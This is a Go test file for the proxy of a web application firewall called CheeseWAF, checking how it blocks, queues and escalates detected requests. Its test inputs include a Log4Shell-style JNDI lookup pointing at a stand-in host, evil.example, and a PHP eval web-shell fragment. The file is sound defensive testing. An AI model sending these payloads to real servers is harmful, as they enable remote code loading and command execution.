package proxy

import (
	"context"
	"net/http"
	"net/http/httptest"
	"net/url"
	"strings"
	"sync"
	"testing"

	"github.com/LaokeQwQ/CheeseWAF/internal/config"
	"github.com/LaokeQwQ/CheeseWAF/internal/engine"
	"github.com/LaokeQwQ/CheeseWAF/internal/engine/semantic"
	"github.com/LaokeQwQ/CheeseWAF/internal/storage"
)

type memoryReviewQueue struct {
	mu    sync.Mutex
	items []*storage.ReviewItem
}

func (q *memoryReviewQueue) Enqueue(_ context.Context, item *storage.ReviewItem) {
	q.mu.Lock()
	defer q.mu.Unlock()
	q.items = append(q.items, item)
}

func (q *memoryReviewQueue) snapshot() []*storage.ReviewItem {
	q.mu.Lock()
	defer q.mu.Unlock()
	out := make([]*storage.ReviewItem, len(q.items))
	copy(out, q.items)
	return out
}

func TestServerEnqueuesEmbeddedDetectionWithoutBlocking(t *testing.T) {
	upstream := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, _ *http.Request) {
		_, _ = w.Write([]byte("ok"))
	}))
	defer upstream.Close()

	cfg := config.Default()
	cfg.Sites[0].Upstreams = []config.UpstreamConfig{{Address: upstream.URL, Weight: 1}}
	cfg.Sites[0].WAF.ParanoiaLevel = 3
	cfg.Protection.IP.Whitelist = nil
	cfg.Protection.IP.Blacklist = nil

	server, err := NewServer(&cfg, engine.NewPipeline(semantic.NewAnalyzer("block", 3)), &captureSink{})
	if err != nil {
		t.Fatal(err)
	}
	queue := &memoryReviewQueue{}
	server.SetReviewQueue(queue)

	prose := "note ${jndi:ldap://evil.example/a} in logs"
	req := httptest.NewRequest(http.MethodPost, "http://localhost/api/articles", strings.NewReader(prose))
	req.Header.Set("Content-Type", "text/plain")
	rec := httptest.NewRecorder()
	server.Handler().ServeHTTP(rec, req)
	if rec.Code != http.StatusOK {
		t.Fatalf("expected pass, code=%d body=%q", rec.Code, rec.Body.String())
	}
	items := queue.snapshot()
	if len(items) != 1 {
		t.Fatalf("expected one review item, got %#v", items)
	}
	if items[0].Shape != "embedded" || items[0].Category == "" {
		t.Fatalf("unexpected review item: %+v", items[0])
	}
}

func TestServerDoesNotEnqueueBlockedIsolatedDetection(t *testing.T) {
	upstream := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, _ *http.Request) {
		_, _ = w.Write([]byte("ok"))
	}))
	defer upstream.Close()

	cfg := config.Default()
	cfg.Sites[0].Upstreams = []config.UpstreamConfig{{Address: upstream.URL, Weight: 1}}
	cfg.Protection.IP.Whitelist = nil
	cfg.Protection.IP.Blacklist = nil

	server, err := NewServer(&cfg, engine.NewPipeline(semantic.NewAnalyzer("block", 3)), &captureSink{})
	if err != nil {
		t.Fatal(err)
	}
	queue := &memoryReviewQueue{}
	server.SetReviewQueue(queue)

	req := httptest.NewRequest(http.MethodGet, "http://localhost/search?s="+url.QueryEscape("eval($_GET['cmd'])"), nil)
	rec := httptest.NewRecorder()
	server.Handler().ServeHTTP(rec, req)
	if rec.Code != http.StatusForbidden {
		t.Fatalf("expected block, code=%d body=%q", rec.Code, rec.Body.String())
	}
	if items := queue.snapshot(); len(items) != 0 {
		t.Fatalf("blocked request must not enqueue, got %#v", items)
	}
}

func TestServerPromotesLevel4EmbeddedToTemporaryBlock(t *testing.T) {
	upstream := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, _ *http.Request) {
		_, _ = w.Write([]byte("ok"))
	}))
	defer upstream.Close()

	cfg := config.Default()
	cfg.Sites[0].Upstreams = []config.UpstreamConfig{{Address: upstream.URL, Weight: 1}}
	cfg.Sites[0].WAF.ParanoiaLevel = 4
	cfg.Sites[0].WAF.SemanticPolicy.PromoteSeconds = 30
	cfg.Protection.IP.Whitelist = nil
	cfg.Protection.IP.Blacklist = nil

	server, err := NewServer(&cfg, engine.NewPipeline(semantic.NewAnalyzer("block", 4)), &captureSink{})
	if err != nil {
		t.Fatal(err)
	}
	queue := &memoryReviewQueue{}
	server.SetReviewQueue(queue)

	prose := "note ${jndi:ldap://evil.example/a} in logs"
	first := httptest.NewRequest(http.MethodPost, "http://localhost/api/articles", strings.NewReader(prose))
	first.Header.Set("Content-Type", "text/plain")
	firstRec := httptest.NewRecorder()
	server.Handler().ServeHTTP(firstRec, first)
	if firstRec.Code != http.StatusOK {
		t.Fatalf("first embedded hit at level 4 must pass, code=%d", firstRec.Code)
	}
	if items := queue.snapshot(); len(items) != 1 {
		t.Fatalf("expected one review item after first pass, got %#v", items)
	}

	second := httptest.NewRequest(http.MethodPost, "http://localhost/api/articles", strings.NewReader(prose))
	second.Header.Set("Content-Type", "text/plain")
	secondRec := httptest.NewRecorder()
	server.Handler().ServeHTTP(secondRec, second)
	if secondRec.Code != http.StatusForbidden {
		t.Fatalf("promoted window must block later embedded hit, code=%d body=%q", secondRec.Code, secondRec.Body.String())
	}
	if items := queue.snapshot(); len(items) != 1 {
		t.Fatalf("blocked promote must not enqueue again, got %#v", items)
	}
}

func TestServerEnqueuesLevel5BlockedForModel(t *testing.T) {
	upstream := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, _ *http.Request) {
		_, _ = w.Write([]byte("ok"))
	}))
	defer upstream.Close()

	cfg := config.Default()
	cfg.Sites[0].Upstreams = []config.UpstreamConfig{{Address: upstream.URL, Weight: 1}}
	cfg.Sites[0].WAF.ParanoiaLevel = 5
	cfg.Protection.IP.Whitelist = nil
	cfg.Protection.IP.Blacklist = nil

	server, err := NewServer(&cfg, engine.NewPipeline(semantic.NewAnalyzer("block", 5)), &captureSink{})
	if err != nil {
		t.Fatal(err)
	}
	queue := &memoryReviewQueue{}
	server.SetReviewQueue(queue)

	req := httptest.NewRequest(http.MethodGet, "http://localhost/search?s="+url.QueryEscape("eval($_GET['cmd'])"), nil)
	req.Header.Set("User-Agent", "ReviewAgent/1.0")
	req.Header.Set("Accept-Language", "zh-CN")
	rec := httptest.NewRecorder()
	server.Handler().ServeHTTP(rec, req)
	if rec.Code != http.StatusForbidden {
		t.Fatalf("expected block, code=%d body=%q", rec.Code, rec.Body.String())
	}
	items := queue.snapshot()
	if len(items) != 1 {
		t.Fatalf("level 5 block must still enqueue for the model, got %#v", items)
	}
	if items[0].Status != "blocked" || items[0].Decision != "block_now" || items[0].ProtectionLevel != 5 {
		t.Fatalf("unexpected level 5 review item: %+v", items[0])
	}
	if items[0].Fingerprint == "" {
		t.Fatalf("level 5 review item must record fingerprint: %+v", items[0])
	}
}

// A semantic pass can still attach review evidence. Exercise the real pipeline
// merge with an independent detector, without relying on a particular signature.
type embeddedReviewDetector struct{ path string }

func (d embeddedReviewDetector) ID() string    { return "test.embedded-review" }
func (d embeddedReviewDetector) Name() string  { return d.ID() }
func (d embeddedReviewDetector) Priority() int { return 290 }
func (d embeddedReviewDetector) Detect(_ context.Context, c *engine.RequestContext) (*engine.DetectionResult, error) {
	if c.Request.URL.Path == d.path {
		c.Metadata["review_candidate"] = map[string]any{
			"category": "sqli", "severity": "high", "shape": "embedded",
			"protection_level": 4, "payload": "synthetic review evidence",
		}
	}
	return nil, nil
}

func TestReviewPromotionWithConcurrentFinding(t *testing.T) {
	logHit := engine.DetectionResult{Detected: true, DetectorID: "test.other", Category: "rce", Severity: engine.SeverityHigh, Action: engine.ActionLog, Confidence: 0.99}
	belowThreshold := logHit
	belowThreshold.Action, belowThreshold.Confidence, belowThreshold.ContinueInspection = engine.ActionBlock, 0.1, true
	block := logHit
	block.Action, block.ContinueInspection = engine.ActionBlock, true
	closed := logHit
	closed.Category, closed.Action = "detection_budget", engine.ActionChallenge
	for _, tc := range []struct {
		name                     string
		hit                      engine.DetectionResult
		candidatePath, mode      string
		inactive                 bool
		wantAction, wantCategory string
	}{
		{"log", logHit, "/article", "block", false, "block", "sqli"},
		{"policy log", belowThreshold, "/article", "block", false, "block", "sqli"},
		{"already blocked", block, "/article", "block", false, "block", "rce"},
		{"closed challenge", closed, "/article", "block", false, "challenge", "detection_budget"},
		{"inactive", logHit, "/article", "block", true, "log", "rce"},
		{"no candidate", logHit, "", "block", false, "log", "rce"},
		{"monitor site", logHit, "/article", "monitor", false, "log", "rce"},
	} {
		t.Run(tc.name, func(t *testing.T) {
			pipeline := engine.NewPipeline(staticDetector{result: &tc.hit}, embeddedReviewDetector{tc.candidatePath})
			server, sink := newRewriteWAFServer(t, "/target", pipeline, func(cfg *config.Config) {
				waf := &cfg.Sites[0].WAF
				waf.ParanoiaLevel, waf.Mode = 4, tc.mode
				waf.SemanticPolicy.PromoteSeconds = 30
			})
			if !tc.inactive {
				server.promotes.Arm(server.SiteForHost("localhost").ID, 30, server.wallNow())
			}
			rec := httptest.NewRecorder()
			server.Handler().ServeHTTP(rec, httptest.NewRequest(http.MethodGet, "http://localhost/article", nil))
			if len(sink.entries) != 1 {
				t.Fatalf("events=%d", len(sink.entries))
			}
			entry := sink.entries[0]
			if entry.Action != tc.wantAction || entry.Category != tc.wantCategory {
				t.Fatalf("got %s/%s, want %s/%s", entry.Action, entry.Category, tc.wantAction, tc.wantCategory)
			}
			if tc.wantAction == "log" {
				if rec.Code != http.StatusOK || rec.Header().Get("X-Upstream-URI") != "/article" {
					t.Fatalf("expected forwarding, status=%d", rec.Code)
				}
			} else if rec.Header().Get("X-Upstream-URI") != "" {
				t.Fatal("enforced request reached origin")
			}
			if tc.wantCategory == "sqli" && (rec.Code != http.StatusForbidden || entry.DetectorID != "semantic.analyzer.sqli" || entry.Message != "promoted protection window") {
				t.Fatalf("promotion was not attributed to the review evidence: status=%d event=%+v", rec.Code, entry)
			}
		})
	}
}

type rewritePromotionPipeline struct {
	candidatePath  string
	challengeOther bool
}

func (p rewritePromotionPipeline) Detect(ctx context.Context, c *engine.RequestContext) (*engine.DetectionResult, error) {
	_, _ = (embeddedReviewDetector{p.candidatePath}).Detect(ctx, c)
	if c.Request.URL.Path != p.candidatePath && p.challengeOther {
		return &engine.DetectionResult{Detected: true, Category: "detection_incomplete", Action: engine.ActionChallenge}, nil
	}
	return &engine.DetectionResult{Detected: true, Category: "rce", Action: engine.ActionLog}, nil
}

func TestReviewPromotionAcrossRewriteIdentities(t *testing.T) {
	for _, tc := range []struct {
		name, candidatePath string
		challengeOther      bool
		wantAction, wantURI string
	}{
		{"public review", "/original", false, "block", "/original"},
		{"target review", "/target", false, "block", "/target"},
		{"target challenge", "/original", true, "challenge", "/target"},
		{"public challenge", "/target", true, "challenge", "/original"},
	} {
		t.Run(tc.name, func(t *testing.T) {
			server, sink := newRewriteWAFServer(t, "/target", engine.NewPipeline(), func(cfg *config.Config) {
				cfg.Sites[0].WAF.ParanoiaLevel = 4
				cfg.Sites[0].WAF.SemanticPolicy.PromoteSeconds = 30
			})
			server.pipeline = rewritePromotionPipeline{tc.candidatePath, tc.challengeOther}
			server.promotes.Arm(server.SiteForHost("localhost").ID, 30, server.wallNow())
			rec := httptest.NewRecorder()
			server.Handler().ServeHTTP(rec, httptest.NewRequest(http.MethodGet, "http://localhost/original", nil))
			if rec.Header().Get("X-Upstream-URI") != "" || len(sink.entries) != 1 {
				t.Fatalf("status=%d events=%d", rec.Code, len(sink.entries))
			}
			entry := sink.entries[0]
			if entry.Action != tc.wantAction || entry.Metadata[selectedInspectionURIKey] != tc.wantURI || entry.Metadata[reviewCandidateURIKey] != tc.candidatePath {
				t.Fatalf("action=%s inspection=%v review=%v", entry.Action, entry.Metadata[selectedInspectionURIKey], entry.Metadata[reviewCandidateURIKey])
			}
		})
	}
}

func TestReviewPromotionRespectsSiteAndRoute(t *testing.T) {
	srv := &Server{promotes: newPromoteTable()}
	srv.promotes.Arm("tenant", 30, srv.wallNow())
	for _, tc := range []struct {
		name, mode     string
		level, seconds int
		pin            string
		wantRank       int
	}{
		{"monitor", "monitor", 4, 30, "", rankPass},
		{"record only", "block", 0, 30, "", rankPass},
		{"disabled on reload", "block", 4, 0, "", rankPass},
		{"explicit observe", "block", 4, 30, config.SemanticActionObserve, rankPass},
		{"explicit challenge", "block", 4, 30, config.SemanticActionChallenge, rankChallenge},
		{"active", "block", 4, 30, "", rankPromotion},
	} {
		t.Run(tc.name, func(t *testing.T) {
			site := config.SiteConfig{ID: "tenant"}
			site.WAF.Enabled, site.WAF.Mode, site.WAF.ParanoiaLevel = true, tc.mode, tc.level
			site.WAF.SemanticPolicy.PromoteSeconds = tc.seconds
			if tc.pin != "" {
				site.WAF.SemanticPolicy.RouteOverrides = []config.SemanticRouteOverride{{Path: "^/article$", Action: tc.pin}}
			}
			view, err := engine.NewRequestContext(httptest.NewRequest(http.MethodGet, "http://localhost/article", nil), site.ID)
			if err != nil {
				t.Fatal(err)
			}
			_, _ = (embeddedReviewDetector{"/article"}).Detect(t.Context(), view)
			decision := srv.decideIdentity(&site, config.ProtectionLevelSmart, view, nil)
			if decision.rank() != tc.wantRank {
				t.Fatalf("rank=%d want=%d", decision.rank(), tc.wantRank)
			}
		})
	}
}
